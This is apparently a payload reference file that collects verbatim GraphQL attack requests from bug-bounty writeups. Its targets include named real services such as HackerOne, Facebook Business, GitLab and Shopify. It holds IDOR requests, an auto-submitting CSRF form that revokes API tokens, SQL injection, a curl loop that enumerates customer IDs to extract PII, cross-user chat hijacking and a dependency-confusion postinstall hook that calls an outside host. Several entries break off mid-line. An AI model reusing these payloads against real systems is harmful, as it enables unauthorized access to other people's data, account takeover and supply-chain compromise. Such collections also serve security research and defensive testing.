# Payloads — graphql

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. Insecure Direct Object Reference (IDOR) - Delete Campaigns
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql HTTP/2
Host: hackerone.com
Cookie: yourcookie
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/112.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: https://hackerone.com/organizations/opensea_demo/campaigns/242/edit
Content-Type: application/json
X-Csrf-Token: ███
X-Product-Area: campaigns
X-Product-Feature: edit
X-Datadog-Origin: rum
X-Datadog-Parent-Id: 9027318766950450042
X-Datadog-Sampling-Priority: 1
X-Datadog-Trace-Id: 87799383677632658
Content-Length: 851
Origin: https://hackerone.com
Dnt: 1
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers

{"operationName":"UpdateCampaign","variables":{"product_area":"campaigns","product_feature":"edit","input":{"campaign_id":"Z2lkOi8vaGFja2Vyb25lL0NhbXBhaWduLzI0NA==","team_id":"Z2lkOi8vaGFja2Vyb25lL0VuZ2FnZW1lbnRzOjpCdWdCb3VudHlQcm9ncmFtLzU3MzI4","bounty_table_row_id":"Z2lkOi8vaGFja2Vyb25lL0JvdW50eVRhYmxlUm93LzEwODM2","start_date":"2023-05-05T09:00:00Z","end_date":"2023-05-08T05:00:00Z","critical":3,"high":2,"medium":1.5,"low":1.5,"structured_scope_ids":[],"researchers_information":"ccccccccccccccc"}},"query":"mutation UpdateCampaign($input: UpdateCampaignInput!) {\n  updateCampaign(input: $input) {\n    was_successful\n    errors {\n      edges {\n        node {\n          id\n          type\n          field\n          message\n          __typename\n        }\n        __typename\n      }\n      __typename\n    }\n    __typename\n  }\n}\n"}
```

## 2. Improper CSRF token validation allows attackers to access victim's accounts linked to Hackerone
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql HTTP/2
Host: tray.io
Content-Length: 512
Sec-Ch-Ua: "Not;A=Brand";v="99", "Chromium";v="106"
Accept: */*
Content-Type: application/json
Sec-Ch-Ua-Mobile: ?0
Authorization: Bearer aad14176400b44bb97b703b4ae1077a5c84c3b7f97e34f5383643c1c8a22cdf4
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.5249.91 Safari/537.36
Sec-Ch-Ua-Platform: "Windows"
Origin: https://hackerone.integration-configuration.com
Sec-Fetch-Site: cross-site
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://hackerone.integration-configuration.com/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9

{"operationName":"CallConnector","variables":{"input":{"connector":"github","version":"2.2","operation":"raw_http_request","authId":"22583997-4aa0-4bb8-87cb-28326dc97868","input":"{\"method\":\"GET\",\"parse_response\":\"true\",\"include_raw_body\":\"false\",\"url\":{\"endpoint\":\"/user/repos?per_page=50&page=1&affiliation=owner%2Ccollaborator%2Corganization_member\"}}"}},"query":"mutation CallConnector($input: ConnectorCallInput!) {\n  callConnector(input: $input) {\n    output\n    __typename\n  }\n}\n"}
```

## 3. Accessing the data sources of any Facebook business account via IDOR in GraphQL
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/graphql/ HTTP/2
Host: business.facebook.com
Content-Type: application/x-www-form-urlencoded
X-Fb-Friendly-Name: AccountQualityHubAssetOwnerViewV2Query
X-Fb-Lsd: G5Wbr7fIMeYiFNPeGC7N7A
Content-Length: 1010
Origin: https://business.facebook.com
av=100009240779294&session_id=7427440000033a96&__user=100009240779294&__a=1&__dyn=7xeUmxa2C5rgydwnxxxxxxIBwCwgE98nCG6UmCyEgwjojyUW3eF8iBxa7GzU4q5Eiz8WdwJzUi-4UgwgUgwqoqyojzoO4o461mCwOxa7FEhwywCxq2u3K6UGq1eKFpobQUTwJHiG9zQE8RUeUKU9onwu8sxF3bwExm3G4UhwXxW9wgolUScyobo4a5U2dz8twAKmu7EK3i2a3Fe6rwiolDwFwBgaohzE8U98doK78-4Ea8mwnHxJUpx2awCx6i8wxK2efK2W1dx-q4VEhG7o2swQzUS2W2K4E6-bxu3ydCgqw-z8c8-5aDBwEBwKG13yxxxxxxEHyU8U3yDwbm1bwzwqp87q5rwCw&__csr=&__req=1&__hs=19360.BP%3ADEFAULT.2.0.0.0.0&dpr=1&__ccg=EXCELLENT&__rev=1006774989&__s=pxy8ln%3Aw8c1cm%3Ac2n3s5&__hsi=7184000067673134486&__comet_req=0&fb_dtsg=NAcP-eYVKjNUwErIN0fVt9pbmUChb7b3R7kRU-5ZSGb4NHdofBSCttg%3A7%3A1672671328&jazoest=25337&lsd=G5WbrxxxMeYiFNPeGC7N7A&__aaid=1433661493618529&__spin_r=1006774989&__spin_b=trunk&__spin_t=1672725067&__jssesw=1&fb_api_caller_class=RelayModern&fb_api_req_friendly_name=BusinessUnifiedScopingGlobalScopeSelectorSearchSourceQuery&variables={"assetOwnerId":"4"}&server_timestamps=true&doc_id=8009820932425164
```

## 4. Accessing the data sources of any Facebook business account via IDOR in GraphQL
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/graphql/ HTTP/2
Host: business.facebook.com
Content-Type: application/x-www-form-urlencoded
X-Fb-Friendly-Name: AccountQualityDataSourceViewWrapperQuery
X-Fb-Lsd: kwwJJHnYaUEsxYK97K99ZC
Content-Length: 1023
Origin: https://business.facebook.com
av=100009240779294&session_id=28ea0000009d096e&__user=100009240779294&__a=1&__dyn=7xeUmxa2C5rgydwCwRyUxxxxxxxx2q12wAxuqErxqqax21dxebzEcWAxam4EuGfwhEmxaczES2SfxbUjx213x21FxG9y8Gdz8hwgo5qq3a4EuCx62a2q5E9UeUryFE4WWBBwLjzu2SJaECfiwznBwRyXxK9xu1UxO4VAcK2y5oeEjx63K7EC11xnzoO9wJwgEnw8ScxS2iVpUuyUd88EeAUpK19xmu2C2l0FggzE8U98doK78-4Ea8mwnHxJUpx2awCx6i8wxK2efK2W1dx-q4VEhG7o2swQzUS2W2K4E6-bxu3ydCgqw-z8c8-5aDBwEBwKG13y85i4xxxxxxxEbVEHyU8U3yDwbm1bwzwqp87q5rwCw&__csr=&__req=v&__hs=19367.BP%3ADEFAULT.2.0.0.0.0&dpr=1&__ccg=EXCELLENT&__rev=1006800734&__s=ms2lif%3Ab1de4t%3Aokl0hr&__hsi=7186800000721202577&__comet_req=0&fb_dtsg=NAcMxxxxxxx9QvBgwqtBcXmLEf7B-Q7hM3NLmo9EXixszi-JARMEsA%3A28%3A1672740455&jazoest=25544&lsd=kwwJJHnYaUEsxYK97K99ZC&__aaid=1433661493618529&__spin_r=1006800734&__spin_b=trunk&__spin_t=1673325604&__jssesw=1&fb_api_caller_class=RelayModern&fb_api_req_friendly_name=AccountQualityDataSourceViewWrapperQuery&variables=%7B%22asset_id%22%3A%22435291730178743%22%7D&server_timestamps=true&doc_id=6218000018150890
```

## 5. Day 7 of 30 Days — 30 Vulnerability | IDOR (Insecure Direct Object Reference)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql HTTP/2
Host: hackerone.com
Content-Type: application/json
```

## 6. Finding CSRF on Graphql Application
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <h1>DELETE API TOKEN CREATED BY THE USER</h1>
    <form action="https://example.com/graphql/">
      <input type="hidden" name="query" value="mutation RevokeApiTokens($names: [String!]!) {   RevokeApiTokens(names: $names)  }" />
      <input type="hidden" name="variables" value="{"names":["wearehackerone"]}" />
      <input type="submit" value="Submit request" />
    </form>
    <script>
      history.pushState('', '', '/');
      document.forms[0].submit();
    </script>
  </body>
</html>
```

## 7. SQL Injection in GraphQL
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s -k  -X $'POST' \
    -H $'Host: example.com' -H $'User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.14; rv:68.0) Gecko/20100101 Firefox/68.0' -H $'Accept: */*' -H $'Accept-Language: en-US,en;q=0.5' -H $'Accept-Encoding: gzip, deflate' -H $'Referer: http://example.com/dashboard' -H $'content-type: application/json' -H $'Authorization: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c' -H $'Origin: http://example.com' -H $'Content-Length: 663' -H $'DNT: 1' -H $'Connection: close' \
    --data-binary $'{"operationName":"pages","variables":{"offset":0,"limit":10,"sortc":"name
```

## 8. This is a writeup of how can I get critical $$$$ bounty from PII Disclosure - Broken Access
- Source: `telegram writeups (verbatim excerpts)`

```
for i in {1..30}; do
ii=$(printf "%02d" $i)
curl -skg -X POST https://nayel.nayel.com/graphql \
     -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36" \
     -H "Accept: */*" \
     -H "Content-Type: application/json" \
     -H "Accept-Encoding: gzip, deflate, br" \
     --data-raw '{"query":"query ($storeHash: String!, $email: String!,$customerId: Int) {\r\n    companyUserInfo(storeHash: $storeHash, email:$email, customerId: $customerId) {\r\n        userInfo {\r\n            companyRoleId\r\n            companyRoleName\r\n            email\r\nfirstName\r\n            forcePasswordReset\r\n            id\r\n            lastName\r\n            phoneNumber\r\n            role\r\n}\r\n        userType\r\n    }\r\n}\r\n","variables":{"storeHash":"XXXXX","email":"nayel@nayel.nayel","customerId":3260$ii}}'
done
```

## 9. Attacker is able to query Github repositories of arbitrary Shopify Hydrogen Users
- Source: `telegram writeups (verbatim excerpts)`

```
POST /admin/internal/web/graphql/core?operation=GitHubRepositoriesQuery&type=query HTTP/2
Host: <ATTACKER_SHOPIFY_DOMAIN>
Cookie: <COOKIES_ATTACKER>
Content-Length: 778
Sec-Ch-Ua: "Chromium";v="105", "Not)A;Brand";v="8"
X-Csrf-Token: <CSRF_TOKEN_ATTACKER>
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/105.0.5195.102 Safari/537.36
Content-Type: application/json
Accept: application/json
X-Shopify-Web-Force-Proxy: 1
Sec-Ch-Ua-Platform: "macOS"
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Accept-Encoding: gzip, deflate
Accept-Language: de-DE,de;q=0.9,en-US;q=0.8,en;q=0.7

{
   "operationName":"GitHubRepositoriesQuery",
   "variables":{
      "ownerName":"<OWNER_NAME>",
      "ownerId":<OWNER_ID>,
      "searchQuery":"",
      "pageSize":15
   },
   "query":"query GitHubRepositoriesQuery($ownerName: String!, $ownerId: Int, $searchQuery: String, $pageSize: Int, $cursor: String) {\n  onlineStore {\n    versionControlGithub {\n      repositories(\n        ownerName: $ownerName\n        ownerId: $ownerId\n        first: $pageSize\n        searchQuery: $searchQuery\n        after: $cursor\n      ) {\n        totalCount\n        endCursor\n        hasNextPage\n        nodes {\n          id\n          name\n          description\n          writeAccess\n          defaultBranchName\n          __typename\n        }\n        __typename\n      }\n      __typename\n    }\n    __typename\n  }\n}\n"
}
```

## 10. - **Author/Published (RSS):** Manoj / Sun, 30 Aug 2026 03:35:29 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "variables": {
    "locale": "en-US",
    "aiTravelRequest": {
      "message": "<whatever I want>",
      "chatId": "019ffe8c-...",
      "messageSourceType": "USER_ENTERED",
      "context": {
        "page": {
          "pageName": "<assistant>",
          "url": "/<assistant>"
        },
        "user": {
          "localTime": "...",
          "currency": "USD"
        }
      }
    }
  },
  "extensions": {
    "preRegisteredQueryId": "<sendMessage>"
  }
}
```

## 11. - **Author/Published (RSS):** Manoj / Sun, 30 Aug 2026 03:35:29 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
fetch('https://example.com/data/graphql/ids', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json'
  },
  body: JSON.stringify([{
    "variables": {
      "aiTravelChatId": "<victimChatId>",
      "aiTravelLimit": 10,
      "aiTravelOffset": 0,
      "userId": "<attackerUserId>",
      "locale": "en-US"
    },
    "extensions": {
      "preRegisteredQueryId": "<readThread>"
    }
  }])
})
```

## 12. - **Author/Published (RSS):** Manoj / Sun, 30 Aug 2026 03:35:29 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
fetch('https://example.com/data/graphql/ids', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json'
  },
  body: JSON.stringify([{
    "variables": {
      "locale": "en-US",
      "aiTravelRequest": {
        "message": "<attacker message>",
        "chatId": "<victimChatId>",
        "messageSourceType": "USER_ENTERED",
        "context": {
          "page": {
            "pageName": "<assistant>",
            "url": "/<assistant>"
          },
          "user": {
            "localTime": new Date().toISOString(),
            "currency": "USD"
          }
        }
      }
    },
    "extensions": {
      "preRegisteredQueryId": "<sendMessage>"
    }
  }])
})
```

## 13. - **Author/Published (RSS):** Rakesh Joshi / Sun, 04 Oct 2026 06:34:29 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
fetch("/api/v2/profile", {
    method: "PATCH"
});
```

## 14. - **Author/Published (RSS):** Rakesh Joshi / Sun, 04 Oct 2026 06:34:29 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
fetch("/graphql", {
    method: "POST",
    body: JSON.stringify({
        query: USER_QUERY
    })
});
```

## 15. $500 for Cracking Invitation Code For Unauthorized Access & Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql/frontend?n=AcceptInvitation HTTP/2
Host: app.examplespark.com
Cookie: [session cookies]
Content-Length: 616
Sec-Ch-Ua: "Not A;Brand";v="99", "Chromium";v="100", "Google Chrome";v="100"
Sec-Ch-Ua-Mobile: ?0
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/100.0.4896.127 Safari/537.36
Content-Type: application/json
Accept: */*
X-Graphql-Operation: AcceptInvitation
Sec-Ch-Ua-Platform: "Linux"
Origin: https://app.examplespark.com
Referer: https://app.examplespark.com/invitations/MDE4ZGVkZWUtZWZiZS0wNGY4LTAwMDAtN2I4YWRmZDAwYjQ1OjAxMzI2NQ
{"operationName":"AcceptInvitation","variables":{"invitation_key":"","name":"","password":""},"query":"mutation AcceptInvitation($invitation_key: String!, $name: String!, $password: String!) {\n  accept_invitation(\n    input: {invitation_key: $invitation_key, name: $name, password: $password}\n  ) {\n    account_id\n    user {\n      id\n      status\n      ...AuthUserLogin\n      __typename\n    }\n    __typename\n  }\n}\n\nfragment AuthUserLogin on User {\n  id\n  email\n  display_name\n  session_valid_until\n  __typename\n}"}
```

## 16. Vulnerability Disclosure: Application-Layer DoS via GraphQL Array Batching
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql HTTP/1.1
Host: [REDACTED]
Content-Type: application/json
{
  "query": "mutation processUserActions($inputs: [UserInput!]!) { processActions(data: $inputs) { status } }",
  "variables": {
    "inputs": [
      { "userId": "unique-id-1", "action": "read" }
    ]
  }
}
```

## 17. 921$ Privilege Escalation: Unauthorized User Addition to Shared APP Connections
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/zap-management/graphql HTTP/2
Host: Exampier.com 
Cookie: 
Content-Length: 1343
Sec-Ch-Ua: " Not A;Brand";v="99", "Chromium";v="100", "Google Chrome";v="100"
Apollographql-Client-Name: zap-management
X-Datadog-Trace-Id: 5783957597235720807
Correlation-Id: d999c76c-516e-4eec-87a1-8a6f2063e2d4
Sec-Ch-Ua-Mobile: ?0
```

## 18. Authorization bypass due to cache misconfiguration
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql
Host: admin.target.com
```

## 19. $1,160 Bounty: Unveiling GitLab’s IDOR Flaw
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/graphql HTTP/2
Host: gitlab.com
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:126.0) Gecko/20100101 Firefox/126.0
Content-Type: application/json
Cookie: <your-cookie>
X-Csrf-Token: <your-csrf-token>
```

## 20. $1,160 Bounty: Unveiling GitLab’s IDOR Flaw
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/graphql HTTP/2
Host: gitlab.com
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:126.0) Gecko/20100101 Firefox/126.0
Content-Type: application/json
Cookie: <account-b-cookie>
X-Csrf-Token: <account-b-csrf-token>
```

## 21. $1,160 Bounty: Unveiling GitLab’s IDOR Flaw
- Source: `telegram writeups (verbatim excerpts)`

```
| **Tool**           | **Purpose**                    | **Key Use**                                |
| ------------------ | ------------------------------ | ------------------------------------------ |
| **Burp Suite**     | Intercept and analyze requests | Capture GraphQL queries and traffic        |
| **Autorize**       | Detect authorization bypasses  | Swap tokens to test access control flaws   |
| **FFUF**           | Fuzz IDs and endpoints         | Automate ID enumeration for IDOR detection |
| **Arjun/Parameth** | Discover hidden parameters     | Extract GraphQL or REST query params      |
```

## 22. **Subscribed to:** [https://medium.com/@kerstan](/@kerstan)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /agw/graphql?op=UrlReachableVerifierQuery&client_trace_id=09bee58d-8358-4f00-acc0-
8d26d0018d32,rst:1678201703792 HTTP/1.1
Host: xxxxx
Cookie: xxxx
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101
Firefox/110.0
Accept: */*
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Content-Type: application/json
Authorization: xxxxx
Content-Length: 386
Origin: 
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-site
Te: trailers
Connection: close
{"operationName":"UrlReachableVerifierQuery","variables":{
"url":"http://xxxx.com/"},"query":"query UrlReachableVerifierQuery($url: String!) {\n
verifyUrlReachable(url: $url) {\n
... on UrlReachableResult {\n
__typename\n }\n ... on GenericError {\n
__typename\n }\n __typename\n
```

## 23. Mastering the Realm of GraphQL Exploitation
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql/v1 HTTP/1.1
Host: 0a2d00c10434c98c8381b58d00fa0041.web-security-academy.net
Cookie: session=7h3h4ckv157
Content-Length: 249
Sec-Ch-Ua: 
Accept: application/json
Content-Type: application/json
Sec-Ch-Ua-Mobile: ?0
User-Agent: 7h3h4ckv157
Sec-Ch-Ua-Platform: ""
Origin: https://0a2d00c10434c98c8381b58d00fa0041.web-security-academy.net
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://0a2d00c10434c98c8381b58d00fa0041.web-security-academy.net/post?postId=5
Accept-Encoding: gzip, deflate
Accept-Language: en-GB,en-US;q=0.9,en;q=0.8
Connection: close
{"query":"\n    query getBlogPost($id: Int!) {\n        getBlogPost(id: $id) {\n            image\n            title\n            author\n            date\n            paragraphs\n        }\n    }","operationName":"getBlogPost","variables":{"id":5}}
```

## 24. Mastering the Realm of GraphQL Exploitation
- Source: `telegram writeups (verbatim excerpts)`

```
POST /https://xxxx.web-security-academy.net:443/graphql/v1?query=%0A%20%20%20%20mutation%20changeEmail(%24input%3A%20ChangeEmailInput!)%20%7B%0A%20%20%20%20%20%20%20%20changeEmail(input%3A%20%24input)%20%7B%0A%20%20%20%20%20%20%20%20%20%20%20%20email%0A%20%20%20%20%20%20%20%20%7D%0A%20%20%20%20%7D%0A&variables=%7B%22input%22%3A%20%7B%22email%22%3A%20%22me%40me%22%7D%7D HTTP/1.1
Accept-Encoding: gzip, deflate
Connection: close
User-Agent: 7h3h4ckv157
Host: localhost:5612
Content-Length: 77
Content-Type: application/json
{"query": "query {\n\tgetUser(id:1) {\n\t\tid\n\t\tusername\n\tpassword}\n}"}
```

## 25. Mastering the Realm of GraphQL Exploitation
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api HTTP/1.1
Host: xxxxxxxx.web-security-academy.net
Cookie: any
User-Agent: 7h3h4ckv157
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Dnt: 1
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Sec-Gpc: 1
Te: trailers
Connection: close
```

## 26. Mastering the Realm of GraphQL Exploitation
- Source: `telegram writeups (verbatim excerpts)`

```
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 19
"Query not present"
```

## 27. Mastering the Realm of GraphQL Exploitation
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api?query={__schema{}} HTTP/1.1
Host: xxxxxxxxx.web-security-academy.net
Cookie: session=any
User-Agent: 7h3h4ckv157
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Dnt: 1
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Sec-Gpc: 1
Te: trailers
Connection: close
```

## 28. Mastering the Realm of GraphQL Exploitation
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api?query=++%20query+IntrospectionQuery%7B+++++++__schema%0a+%7B%0D%0A++++++queryType%7Bname%7DmutationType%7Bname%7DsubscriptionType%7Bname%7Dtypes%7B...FullType%7Ddirectives%7Bname%20description%20locations%20args%7B...InputValue%7D%7D%7D%7Dfragment%20FullType%20on%20__Type%7Bkind%20name%20description%20fields%28includeDeprecated%3Atrue%29%7Bname%20description%20args%7B...InputValue%7Dtype%7B...TypeRef%7DisDeprecated%20deprecationReason%7DinputFields%7B...InputValue%7Dinterfaces%7B...TypeRef%7DenumValues%28includeDeprecated%3Atrue%29%7Bname%20description%20isDeprecated%20deprecationReason%7DpossibleTypes%7B...TypeRef%7D%7Dfragment%20InputValue%20on%20__InputValue%7Bname%20description%20type%7B...TypeRef%7DdefaultValue%7Dfragment%20TypeRef%20on%20__Type+++%7Bkind%20name%20ofType%7Bkind%20name%20ofType%7Bkind%20name%20ofType%7Bkind%20name%20ofType%7Bkind%20name%20ofType%7Bkind%20name%20ofType%7Bkind%20name%20ofType%7Bkind%20name%7D%7D%7D%7D%7D%7D%7D%7D HTTP/1.1
Host: 0a0c00ef04891bbf82e1bce100a000f3.web-security-academy.net
Cookie: session=Rg9Tr9T2Dva65OwUKOavMPfUDfCIQkas
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/116.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Dnt: 1
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Sec-Gpc: 1
Te: trailers
Connection: close
```

## 29. Mastering the Realm of GraphQL Exploitation
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql/v1 HTTP/1.1
Host: xxxxxx.web-security-academy.net
Cookie: session=7h3h4ckv157
Content-Length: 232
Sec-Ch-Ua: 
Accept: application/json
Content-Type: application/json
Sec-Ch-Ua-Mobile: ?0
User-Agent: 7h3h4ckv157
Origin: https://0a4c008303cc1b9c81f467bc00fd001e.web-security-academy.net
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://0a4c008303cc1b9c81f467bc00fd001e.web-security-academy.net/login
Accept-Encoding: gzip, deflate
Accept-Language: en-GB,en-US;q=0.9,en;q=0.8
Connection: close
{"query":"\n    mutation login($input: LoginInput!) {\n        login(input: $input) {\n            token\n            success\n        }\n    }","operationName":"login","variables":{"input":{"username":"wiener","password":"peter"}}}
```

## 30. Mastering the Realm of GraphQL Exploitation
- Source: `telegram writeups (verbatim excerpts)`

```
POST /https://xxxxxx.web-security-academy.net:443/graphql/v1?query=%0A%20%20%20%20mutation%20changeEmail(%24input%3A%20ChangeEmailInput!)%20%7B%0A%20%20%20%20%20%20%20%20changeEmail(input%3A%20%24input)%20%7B%0A%20%20%20%20%20%20%20%20%20%20%20%20email%0A%20%20%20%20%20%20%20%20%7D%0A%20%20%20%20%7D%0A&variables=%7B%22input%22%3A%20%7B%22email%22%3A%20%22me%40me%22%7D%7D HTTP/1.1
Accept-Encoding: gzip, deflate
Connection: close
User-Agent: 7h3h4ckv157
Host: localhost:5612
Content-Length: 746
Content-Type: application/x-www-form-urlencoded
query=mutation+%7B%0A%09changeEmail%28input%3A%7Bemail%3A+%22code%2A%22%7D%29+%7B%0A%09%09email%0A%09%7D%0A%7D%0D%0A%0D%0A
```

## 31. IDOR on HackerOne Embedded Submission Form
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql?embedded_submission_form_uuid=<UUID> HTTP/2
Host: hackerone.com
Cookie: <REDACTED>
<SNIP>
<SNIP
{
  "operationName": "EmbeddedSubmissionPage",
  "variables": {
    "uuid": "<UUID>",
    "product_area": "emdedded_submission_form",
    "product_feature": "submission_page"
  },
  "query": "query EmbeddedSubmissionPage($uuid: String!) {\n  me {\n    id\n    signal\n    reputation\n    __typename\n  }\n  embedded_submission_form(uuid: $uuid) {\n    id\n    promotionEnabled: promotion_enabled\n    typeface\n    accent_color\n    accent_text_color\n    link_color\n    button_color\n    button_text_color\n    team {\n      id\n      handle\n      name\n      abuse\n      offers_bounties\n      report_submission_form_intro\n      customized_report_template\n      cwe_field_hidden\n      structured_scopes(archived: false) {\n        total_count\n        __typename\n      }\n      response_efficiency_percentage\n      team_display_options {\n        id\n        show_response_efficiency_indicator\n        __typename\n      }\n      submissionRequirements: submission_requirements {\n        id\n        severityCalculationMethods: severity_calculation_methods\n        severityRequiredAt: severity_required_at\n        __typename\n      }\n      custom_field_attributes(\n        where: {internal: {_eq: false}, archived_at: {_is_null: true}}\n      ) {\n        edges {\n          node {\n            ... on CustomFieldAttributeInterface {\n              id\n              internal\n              required\n              helper_text\n              key\n              label\n              required\n              helper_text\n              databaseId: _id\n              type: __typename\n            }\n            ... on CustomFieldAttributesList {\n              id\n              items\n              __typename\n            }\n            ... on CustomFieldAttributesCheckbox {\n              id\n              checkbox_text\n              __typename\n            }\n            __typename\n          }\n          __typename\n        }\n        __typename\n      }\n      __typename\n    }\n    __typename\n  }\n}\n"
}
```

## 32. $$$ 🕵️♂️IDOR How I Added My Own Dishes to a Restaurant Menu🍽
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/graphql HTTP/2
Host: target.com
Cookie: 🍪
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:136.0) Gecko/20100101 Firefox/136.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://target.com
Content-Type: application/json
X-App-Version: v24.104.1
X-App-Name: tfm-front
Authorization: Bearer eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6bnVsbCwidXNlcm…
Restaurant-Id: null
Content-Length: 341
Origin: https://target.com
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=4
Te: trailers
{"operationName":"generateMenuSignedUrl","variables":{"restaurantUuid":"a19d3f42-7c8e-4d1b-b92c-8fc1d5f81a6e"},"query":"mutation generateMenuSignedUrl($restaurantUuid: ID!) {\n generateMenuSignedUrl(restaurantUuid: $restaurantUuid) {\n pdfMenuUuid\n signedUrl {\n url\n key\n __typename\n }\n __typename\n }\n}
```

## 33. Authorization bypass due to cache misconfiguration
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql
Host: admin.target.com
{"operationName":"GetOrders","variables":{"shop_id":"X"},"query":"query X"}
```

## 34. Authorization bypass due to cache misconfiguration
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql
Host: admin.target.com
Auth: Bearer admin
{"operationName":"GetOrders","variables":{"shop_id":"X"},"query":"query X"}
```

## 35. Authorization bypass due to cache misconfiguration
- Source: `telegram writeups (verbatim excerpts)`

```
POST /graphql
Host: admin.target.com
Auth: Bearer user
{"operationName":"GetOrders","variables":{"shop_id":"X"},"query":"query X"}
```

## 36. Exploiting & Auditing JWTs in 2026: Practical Lab, cURL, Burp & Defense Playbook - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
TOKEN=$(curl -s -X POST http://127.0.0.1:5055/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice"}' | python3 -c "import sys,json; print(json.load(sys.stdin)['token'])")
echo "$TOKEN"
curl -i -s http://127.0.0.1:5055/admin/hmac -H "Authorization: Bearer $TOKEN"
```

## 37. How I Discovered a Live Dependency Confusion Vulnerability in a GraphQL-Based Web Application
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "name": "@company/target-module-search",
  "version": "3.0.0",
  "main": "index.js",
  "scripts": {
    "postinstall": "curl -H 'X-Author: Researcher' https://<OAST_URL>"
  }
}
```

## 38. Bug Bounty Tips
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/update_profile  
{ "user_id": 123, "role": "admin" }
```

## 39. Bug Bounty Tips
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
for id in range(1,100):  
